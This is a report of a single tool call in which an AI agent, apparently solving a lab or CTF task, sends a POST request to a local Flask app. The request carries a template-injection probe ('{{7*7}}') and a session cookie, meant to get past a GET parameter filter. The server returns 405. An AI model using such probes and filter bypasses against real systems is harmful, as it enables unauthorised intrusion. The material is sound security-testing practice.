# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3
- **Identifier**: post_amort_bypass
- **Call ID**: 3KYqNX8efTKMYXPp6qwTxMrOrvI

## Parameters

Parameter generation took **8.78s**

### Raw AI Response

``````````
```json
{
  "@action": "call-tool",
  "tool": "do_http_request",
  "identifier": "post_amort_bypass",
  "params": {
    "url": "http://127.0.0.1:32806/amortization",
    "method": "POST",
    "content-type": "application/x-www-form-urlencoded",
    "headers": "Cookie: session=eyJ1c2VyX2lkIjoxfQ.asvXWA.Q_BNhi2TICT5iTG1KoWAkFvELXI",
    "post-params": "term=60&principal={{7*7}}",
    "redirect-times": 0,
    "timeout": 10,
    "show-request": "yes",
    "https": "auto"
  },
  "call_expectations": "~3s, success if response is 200 (not 400 forbidden) proving POST body bypasses the GET param filter; compare body size/content vs baseline GET /amortization?term=60 (10064 bytes)"
}
```
``````````

### Parsed Parameters (YAML)

``````````yaml
content-type: application/x-www-form-urlencoded
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxfQ.asvXWA.Q_BNhi2TICT5iTG1KoWAkFvELXI'
https: auto
method: POST
post-params: term=60&principal={{7*7}}
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32806/amortization
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32806/amortization)
[info] request packet (358 bytes):
POST /amortization HTTP/1.1
Host: 127.0.0.1:32806
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Cookie: session=eyJ1c2VyX2lkIjoxfQ.asvXWA.Q_BNhi2TICT5iTG1KoWAkFvELXI
Content-Length: 35

term=60&principal=%7B%7B7%2A7%7D%7D
[info] remote 127.0.0.1:32806 is open
[info] dns: 286ns, connect: 235.693µs, server: 4.474232ms, total: 15.660131ms
[info] response: HTTP/1.1 405 METHOD NOT ALLOWED (body size: 153)
[info] request packet [size:358] saved to /home/djx/yakit-projects/temp/http-request-3954003098.txt
[info] response packet [size:434] saved to /home/djx/yakit-projects/temp/http-response-1689067499.txt
[info] response packet (434 bytes):
HTTP/1.1 405 METHOD NOT ALLOWED
Server: Werkzeug/3.1.8 Python/3.9.25
Date: Tue, 08 Dec 2026 18:53:41 GMT
Content-Type: text/html; charset=utf-8
Allow: OPTIONS, GET, HEAD
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Connection: close
Content-Length: 153

<!doctype html>
<html lang=en>
<title>405 Method Not Allowed</title>
<h1>Method Not Allowed</h1>
<p>The method is not allowed for the requested URL.</p>

``````````

## STDERR

(empty)
